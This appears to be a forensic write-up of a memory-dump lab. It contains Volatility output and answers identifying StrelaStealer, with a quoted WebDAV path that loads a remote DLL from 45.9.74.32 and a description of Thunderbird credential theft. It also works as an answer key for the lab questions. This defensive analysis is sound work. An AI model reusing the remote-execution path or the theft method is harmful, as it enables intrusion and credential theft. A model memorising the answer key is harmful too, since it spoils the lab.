Volatility 3 Framework 2.4.0
Progress:  100.00               PDB scanning finished                                
Offset  Proto   LocalAddr       LocalPort       ForeignAddr     ForeignPort     State   PID     Owner   Created

0xc90c08e8d270  TCPv4   127.0.0.1       50185   127.0.0.1       50184   ESTABLISHED     5364    thunderbird.ex  2024-07-15 04:04:00.000000 
0xc90c08be9b40  TCPv4   192.168.19.150  51037   191.237.206.80  443     ESTABLISHED     2820    smartscreen.ex  2024-07-15 06:59:57.000000 
0xc90c0c557b00  TCPv4   192.168.19.150  51003   13.74.129.92    443     ESTABLISHED     440     svchost.exe     2024-07-15 06:58:24.000000 
0xc90c03577010  TCPv4   192.168.19.150  51035   196.204.4.8     80      ESTABLISHED     1260    svchost.exe     2024-07-15 06:59:22.000000 
0xc90c09f8db50  TCPv4   192.168.19.150  51038   45.9.74.32      8888    ESTABLISHED     2416    net.exe 2024-07-15 07:00:06.000000 
0xc90c09873af0  TCPv4   192.168.19.150  49955   93.186.134.98   443     ESTABLISHED     6780    WWAHost.exe     2024-07-04 10:46:51.000000 
0xc90c0d2716a0  TCPv4   192.168.19.150  51034   196.204.4.8     80      ESTABLISHED     1260    svchost.exe     2024-07-15 06:59:22.000000 
0xc90c088a34d0  TCPv4   127.0.0.1       50184   127.0.0.1       50185   ESTABLISHED     5364    thunderbird.ex  2024-07-15 04:04:00.000000 
0xc90c09710a70  TCPv4   192.168.19.150  49948   13.107.6.156    443     ESTABLISHED     6780    WWAHost.exe     2024-07-04 10:46:50.000000 
0xc90c09f953b0  TCPv4   192.168.19.150  50539   192.229.221.95  80      CLOSE_WAIT      7176    SkypeApp.exe    2024-07-15 04:06:55.000000 
0xc90c0c8d6b00  TCPv4   192.168.19.150  51004   23.44.141.39    443     ESTABLISHED     440     svchost.exe     2024-07-15 06:58:25.000000 
0xc90c067e2cb0  TCPv4   0.0.0.0 135     0.0.0.0 0       LISTENING       872     svchost.exe     2024-07-04 10:44:50.000000 
0xc90c067e2cb0  TCPv6   ::      135     ::      0       LISTENING       872     svchost.exe     2024-07-04 10:44:50.000000 
0xc90c067e30d0  TCPv4   0.0.0.0 135     0.0.0.0 0       LISTENING       872     svchost.exe     2024-07-04 10:44:50.000000 
0xc90c03efce90  TCPv4   192.168.19.150  139     0.0.0.0 0       LISTENING       4       System  2024-07-15 06:58:21.000000 
0xc90c03efc230  TCPv4   0.0.0.0 445     0.0.0.0 0       LISTENING       4       System  2024-07-04 10:44:53.000000 
0xc90c03efc230  TCPv6   ::      445     ::      0       LISTENING       4       System  2024-07-04 10:44:53.000000 
0xc90c034af470  TCPv4   0.0.0.0 5040    0.0.0.0 0       LISTENING       1112    svchost.exe     2024-07-04 10:45:00.000000 
0xc90c03efc390  TCPv4   0.0.0.0 7680    0.0.0.0 0       LISTENING       6016    svchost.exe     2024-07-04 10:46:53.000000 
0xc90c03efc390  TCPv6   ::      7680    ::      0       LISTENING       6016    svchost.exe     2024-07-04 10:46:53.000000 
0xc90c067e2b50  TCPv4   0.0.0.0 49664   0.0.0.0 0       LISTENING       636     lsass.exe       2024-07-04 10:44:50.000000 
0xc90c067e2b50  TCPv6   ::      49664   ::      0       LISTENING       636     lsass.exe       2024-07-04 10:44:50.000000 
0xc90c067e21b0  TCPv4   0.0.0.0 49664   0.0.0.0 0       LISTENING       636     lsass.exe       2024-07-04 10:44:50.000000 
0xc90c067e34f0  TCPv4   0.0.0.0 49665   0.0.0.0 0       LISTENING       492     wininit.exe     2024-07-04 10:44:50.000000 
0xc90c067e34f0  TCPv6   ::      49665   ::      0       LISTENING       492     wininit.exe     2024-07-04 10:44:50.000000 
0xc90c067e3230  TCPv4   0.0.0.0 49665   0.0.0.0 0       LISTENING       492     wininit.exe     2024-07-04 10:44:50.000000 
0xc90c067e2e10  TCPv4   0.0.0.0 49666   0.0.0.0 0       LISTENING       656     svchost.exe     2024-07-04 10:44:51.000000 
0xc90c067e2e10  TCPv6   ::      49666   ::      0       LISTENING       656     svchost.exe     2024-07-04 10:44:51.000000 
0xc90c067e3650  TCPv4   0.0.0.0 49666   0.0.0.0 0       LISTENING       656     svchost.exe     2024-07-04 10:44:51.000000 
0xc90c03add0d0  TCPv4   0.0.0.0 49667   0.0.0.0 0       LISTENING       440     svchost.exe     2024-07-04 10:44:51.000000 
0xc90c03add0d0  TCPv6   ::      49667   ::      0       LISTENING       440     svchost.exe     2024-07-04 10:44:51.000000 
0xc90c067e3910  TCPv4   0.0.0.0 49667   0.0.0.0 0       LISTENING       440     svchost.exe     2024-07-04 10:44:51.000000 
0xc90c034af5d0  TCPv4   0.0.0.0 49668   0.0.0.0 0       LISTENING       1864    spoolsv.exe     2024-07-04 10:44:52.000000 
0xc90c034af5d0  TCPv6   ::      49668   ::      0       LISTENING       1864    spoolsv.exe     2024-07-04 10:44:52.000000 
0xc90c034af310  TCPv4   0.0.0.0 49668   0.0.0.0 0       LISTENING       1864    spoolsv.exe     2024-07-04 10:44:52.000000 
0xc90c03efc910  TCPv4   0.0.0.0 49670   0.0.0.0 0       LISTENING       628     services.exe    2024-07-04 10:44:52.000000 
0xc90c03efc910  TCPv6   ::      49670   ::      0       LISTENING       628     services.exe    2024-07-04 10:44:52.000000 
0xc90c03efbcb0  TCPv4   0.0.0.0 49670   0.0.0.0 0       LISTENING       628     services.exe    2024-07-04 10:44:52.000000 
0xc90c0ca302f0  UDPv4   192.168.19.150  137     *       0               4       System  2024-07-15 06:58:21.000000 
0xc90c0ca30160  UDPv4   192.168.19.150  138     *       0               4       System  2024-07-15 06:58:21.000000 
0xc90c0929a630  UDPv6   fe80::48b8:bbd7:ee10:6873       1900    *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c0929ac70  UDPv6   ::1     1900    *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c0929d380  UDPv4   192.168.19.150  1900    *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c092a08a0  UDPv4   127.0.0.1       1900    *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c0884d100  UDPv4   0.0.0.0 5050    *       0               1112    svchost.exe     2024-07-04 10:44:59.000000 
0xc90c0ad61210  UDPv4   0.0.0.0 5353    *       0               1260    svchost.exe     2024-07-15 06:58:21.000000 
0xc90c0ad61210  UDPv6   ::      5353    *       0               1260    svchost.exe     2024-07-15 06:58:21.000000 
0xc90c0ad60400  UDPv4   0.0.0.0 5353    *       0               1260    svchost.exe     2024-07-15 06:58:21.000000 
0xc90c0f154ab0  UDPv4   0.0.0.0 5353    *       0               5488    msedge.exe      2024-07-15 06:58:26.000000 
0xc90c0f155d70  UDPv4   0.0.0.0 5353    *       0               5488    msedge.exe      2024-07-15 06:58:26.000000 
0xc90c0f155d70  UDPv6   ::      5353    *       0               5488    msedge.exe      2024-07-15 06:58:26.000000 
0xc90c0ca30930  UDPv4   0.0.0.0 5355    *       0               1260    svchost.exe     2024-07-15 06:58:21.000000 
0xc90c0ca30930  UDPv6   ::      5355    *       0               1260    svchost.exe     2024-07-15 06:58:21.000000 
0xc90c0ca2ed10  UDPv4   0.0.0.0 5355    *       0               1260    svchost.exe     2024-07-15 06:58:21.000000 
0xc90c0a609060  UDPv6   fe80::48b8:bbd7:ee10:6873       56824   *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c0a60e7e0  UDPv6   ::1     56825   *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c0a60ec90  UDPv4   192.168.19.150  56826   *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c0a60f2d0  UDPv4   127.0.0.1       56827   *       0               5760    svchost.exe     2024-07-15 04:02:24.000000 
0xc90c08c02ad0  UDPv4   0.0.0.0 61311   *       0               7176    SkypeApp.exe    2024-07-15 04:07:14.000000 
0xc90c08c02ad0  UDPv6   ::      61311   *       0               7176    SkypeApp.exe    2024-07-15 04:07:14.000000 
0xc90c08407090  UDPv4   127.0.0.1       64467   *       0               440     svchost.exe     2024-07-04 10:44:53.000000 
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ vol -f 192-Reveal.dmp windows.sessions.Sessions
Volatility 3 Framework 2.4.0
Progress:  100.00               PDB scanning finished                                
Session ID      Session Type    Process ID      Process User Name       Create Time

N/A     -       4       System  -       2024-07-04 10:44:48.000000 
N/A     -       92      Registry        -       2024-07-04 10:44:43.000000 
N/A     -       300     smss.exe        -       2024-07-04 10:44:48.000000 
0       -       416     csrss.exe       /SYSTEM 2024-07-04 10:44:50.000000 
0       -       492     wininit.exe     -       2024-07-04 10:44:50.000000 
0       -       628     services.exe    /SYSTEM 2024-07-04 10:44:50.000000 
0       -       636     lsass.exe       /SYSTEM 2024-07-04 10:44:50.000000 
0       -       748     fontdrvhost.ex  -       2024-07-04 10:44:50.000000 
0       -       764     svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:50.000000 
0       -       872     svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:50.000000 
0       -       440     svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:51.000000 
0       -       420     svchost.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-04 10:44:51.000000 
0       -       656     svchost.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-04 10:44:51.000000 
0       -       1040    svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:51.000000 
0       -       1112    svchost.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-04 10:44:51.000000 
0       -       1260    svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:51.000000 
0       -       1520    svchost.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-04 10:44:51.000000 
0       -       1680    svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:51.000000 
0       -       1688    svchost.exe     -       2024-07-04 10:44:51.000000 
0       -       1696    svchost.exe     -       2024-07-04 10:44:51.000000 
0       -       1864    spoolsv.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:51.000000 
0       -       1944    svchost.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-04 10:44:52.000000 
0       -       1952    svchost.exe     -       2024-07-04 10:44:52.000000 
0       -       2080    svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:52.000000 
0       -       2216    wlms.exe        -       2024-07-04 10:44:52.000000 
0       -       2232    vm3dservice.ex  -       2024-07-04 10:44:52.000000 
0       -       2248    vmtoolsd.exe    WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:52.000000 
0       -       2256    VGAuthService.  -       2024-07-04 10:44:52.000000 
0       -       2272    MsMpEng.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:52.000000 
0       -       2736    dllhost.exe     -       2024-07-04 10:44:53.000000 
0       -       2828    WmiPrvSE.exe    WORKGROUP/DESKTOP-T51LU0E$      2024-07-04 10:44:53.000000 
0       -       2856    msdtc.exe       -       2024-07-04 10:44:53.000000 
0       -       2956    svchost.exe     -       2024-07-04 10:44:53.000000 
0       -       5760    svchost.exe     -       2024-07-04 10:45:13.000000 
0       -       6268    SecurityHealth  -       2024-07-04 10:45:15.000000 
0       -       7792    svchost.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-04 10:46:35.000000 
0       -       6016    svchost.exe     -       2024-07-04 10:46:52.000000 
0       -       7692    SgrmBroker.exe  -       2024-07-04 10:46:53.000000 
0       -       6760    svchost.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-04 10:46:54.000000 
0       -       1728    MicrosoftEdgeU  -       2024-07-15 04:03:38.000000 
0       -       7460    OfficeClickToR  WORKGROUP/DESKTOP-T51LU0E$      2024-07-15 04:06:45.000000 
0       -       8544    dllhost.exe     -       2024-07-15 04:06:51.000000 
0       -       9340    svchost.exe     WORKGROUP/DESKTOP-T51LU0E$      2024-07-15 04:14:05.000000 
0       -       9296    SearchIndexer.  -       2024-07-15 04:16:20.000000 
0       -       7428    audiodg.exe     NT AUTHORITY/LOCAL SERVICE      2024-07-15 06:58:15.000000 
0       -       6388    SearchProtocol  WORKGROUP/DESKTOP-T51LU0E$      2024-07-15 06:58:52.000000 
0       -       8864    SearchFilterHo  WORKGROUP/DESKTOP-T51LU0E$      2024-07-15 06:59:00.000000 
1       -       512     csrss.exe       /SYSTEM 2024-07-04 10:44:50.000000 
1       -       588     winlogon.exe    -       2024-07-04 10:44:50.000000 
1       -       752     fontdrvhost.ex  -       2024-07-04 10:44:50.000000 
1       -       956     dwm.exe /SYSTEM 2024-07-04 10:44:50.000000 
1       -       2388    vm3dservice.ex  -       2024-07-04 10:44:52.000000 
1       -       3216    sihost.exe      DESKTOP-T51LU0E/Elon    2024-07-04 10:44:59.000000 
1       -       3252    svchost.exe     DESKTOP-T51LU0E/Elon    2024-07-04 10:44:59.000000 
1       -       3316    taskhostw.exe   -       2024-07-04 10:44:59.000000 
1       -       3504    ctfmon.exe      DESKTOP-T51LU0E/Elon    2024-07-04 10:44:59.000000 
1       -       3616    userinit.exe    -       2024-07-04 10:44:59.000000 
1       Console 3656    explorer.exe    DESKTOP-T51LU0E/Elon    2024-07-04 10:44:59.000000 
1       -       3148    svchost.exe     DESKTOP-T51LU0E/Elon    2024-07-04 10:45:01.000000 
1       -       4356    StartMenuExper  DESKTOP-T51LU0E/Elon    2024-07-04 10:45:02.000000 
1       -       4500    RuntimeBroker.  -       2024-07-04 10:45:02.000000 
1       -       4696    SearchApp.exe   -       2024-07-04 10:45:03.000000 
1       -       4796    RuntimeBroker.  -       2024-07-04 10:45:03.000000 
1       -       5180    RuntimeBroker.  -       2024-07-04 10:45:09.000000 
1       Console 5488    msedge.exe      DESKTOP-T51LU0E/Elon    2024-07-04 10:45:13.000000 
1       -       5540    msedge.exe      -       2024-07-04 10:45:13.000000 
1       -       5768    msedge.exe      -       2024-07-04 10:45:14.000000 
1       Console 5780    msedge.exe      DESKTOP-T51LU0E/Elon    2024-07-04 10:45:14.000000 
1       -       5792    msedge.exe      -       2024-07-04 10:45:14.000000 
1       -       5848    SecurityHealth  -       2024-07-04 10:45:15.000000 
1       Console 6368    vmtoolsd.exe    DESKTOP-T51LU0E/Elon    2024-07-04 10:45:15.000000 
1       -       6604    TextInputHost.  DESKTOP-T51LU0E/Elon    2024-07-04 10:45:16.000000 
1       -       7540    msedge.exe      -       2024-07-04 10:45:35.000000 
1       -       7176    SkypeApp.exe    -       2024-07-04 10:45:57.000000 
1       -       5088    msedge.exe      -       2024-07-04 10:46:14.000000 
1       -       7848    RuntimeBroker.  -       2024-07-04 10:46:21.000000 
1       -       7336    RuntimeBroker.  -       2024-07-04 10:46:48.000000 
1       -       6780    WWAHost.exe     -       2024-07-04 10:46:50.000000 
1       -       6700    ApplicationFra  DESKTOP-T51LU0E/Elon    2024-07-04 10:46:50.000000 
1       -       6212    dllhost.exe     -       2024-07-04 10:46:52.000000 
1       -       4296    ShellExperienc  -       2024-07-15 04:02:32.000000 
1       -       4780    RuntimeBroker.  -       2024-07-15 04:02:32.000000 
1       -       1200    msedge.exe      -       2024-07-15 04:02:53.000000 
1       Console 5364    thunderbird.ex  DESKTOP-T51LU0E/Elon    2024-07-15 04:03:59.000000 
1       -       4492    thunderbird.ex  -       2024-07-15 04:04:00.000000 
1       -       8600    thunderbird.ex  -       2024-07-15 04:04:03.000000 
1       -       8332    thunderbird.ex  -       2024-07-15 04:04:12.000000 
1       -       7160    SearchApp.exe   -       2024-07-15 04:06:33.000000 
1       -       8280    SkypeBackgroun  -       2024-07-15 04:06:48.000000 
1       Console 8720    notepad.exe     DESKTOP-T51LU0E/Elon    2024-07-15 04:08:10.000000 
1       -       3644    thunderbird.ex  -       2024-07-15 04:09:02.000000 
1       -       3004    thunderbird.ex  -       2024-07-15 04:09:02.000000 
1       -       6568    Calculator.exe  -       2024-07-15 04:09:51.000000 
1       -       1400    RuntimeBroker.  -       2024-07-15 04:09:52.000000 
1       -       1608    taskhostw.exe   DESKTOP-T51LU0E/Elon    2024-07-15 04:13:50.000000 
1       -       10108   AppVShNotify.e  -       2024-07-15 04:14:55.000000 
1       -       4164    SearchProtocol  DESKTOP-T51LU0E/Elon    2024-07-15 04:17:20.000000 
1       -       4464    msedge.exe      -       2024-07-15 04:17:28.000000 
1       -       10136   msedge.exe      -       2024-07-15 04:18:53.000000 
1       -       1880    msedge.exe      -       2024-07-15 04:19:01.000000 
1       -       1920    msedge.exe      -       2024-07-15 06:58:45.000000 
1       -       6404    msedge.exe      -       2024-07-15 06:58:52.000000 
1       -       2820    smartscreen.ex  DESKTOP-T51LU0E/Elon    2024-07-15 06:59:57.000000 
1       -       9112    wordpad.exe     DESKTOP-T51LU0E/Elon    2024-07-15 07:00:03.000000 
1       -       3692    powershell.exe  DESKTOP-T51LU0E/Elon    2024-07-15 07:00:03.000000 
1       -       6892    conhost.exe     DESKTOP-T51LU0E/Elon    2024-07-15 07:00:03.000000 
1       -       2416    net.exe DESKTOP-T51LU0E/Elon    2024-07-15 07:00:06.000000 
1       -       832     svchost.exe     DESKTOP-T51LU0E/Elon    2024-07-15 07:00:06.000000 
N/A     -       1452    MemCompression  -       2024-07-04 10:44:51.000000 
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ 
```

 - Google Dorks: 
     - https://www.joesandbox.com/analysis/1473353/0/html
     - https://any.run/report/14450e1c419ed93e489060572c6b147e00905fbdebbf8d1d156896f7c04e0f93/640507de-ded6-4733-9b09-51adee7e6b94
     - https://www.filescan.io/uploads/6694c725f4acda707fe316e2/reports/7d218de9-9a1f-46cb-904d-e45796adcd9c/overview
     - https://www.abuseipdb.com/check/45.9.74.32
         - 2024-07-14 23:55:00
         - WebDAV Malware: \\\\45.9.74.32@8888\davwwwroot\1567.dll,entry
     - https://www.virustotal.com/gui/ip-address/45.9.74.32
         - 20/94
         - Activity related to STRELASTEALER - according to source Cluster25 - This IPV4 is used by STRELASTEALER. StrelaStealer is actively stealing email account credentials from Outlook and Thunderbird, usually delivered in ISO.Upon execution, StrelaStealer searches the '%APPDATA%\Thunderbird\Profiles\' directory for 'logins.json' (account and password) and 'key4.db' (password database) and exfiltrates their contents to the C2 server.

1. Identifying the name of the malicious process helps in understanding the nature of the attack. What is the name of the malicious process ? powershell.exe
2. Knowing the parent process ID (PID) of the malicious process aids in tracing the process hierarchy and understanding the attack flow. What is the parent PID of the malicious process ? 4120
3. Determining the file name used by the malware for executing the second-stage payload is crucial for identifying subsequent malicious activities. What is the file name that the malware uses to execute the second-stage payload ? 3435.dll
4. Identifying the shared directory on the remote server helps trace the resources targeted by the attacker. What is the name of the shared directory being accessed on the remote server ? davwwwroot
5. What is the MITRE sub-technique ID used by the malware to execute the second-stage payload ? T1218.011
6. Identifying the username under which the malicious process runs helps in assessing the compromised account and its potential impact. What is the username that the malicious process runs under ? Elon
7. Knowing the name of the malware family is essential for correlating the attack with known threats and developing appropriate defenses. What is the name of the malware family ? StrelaStealer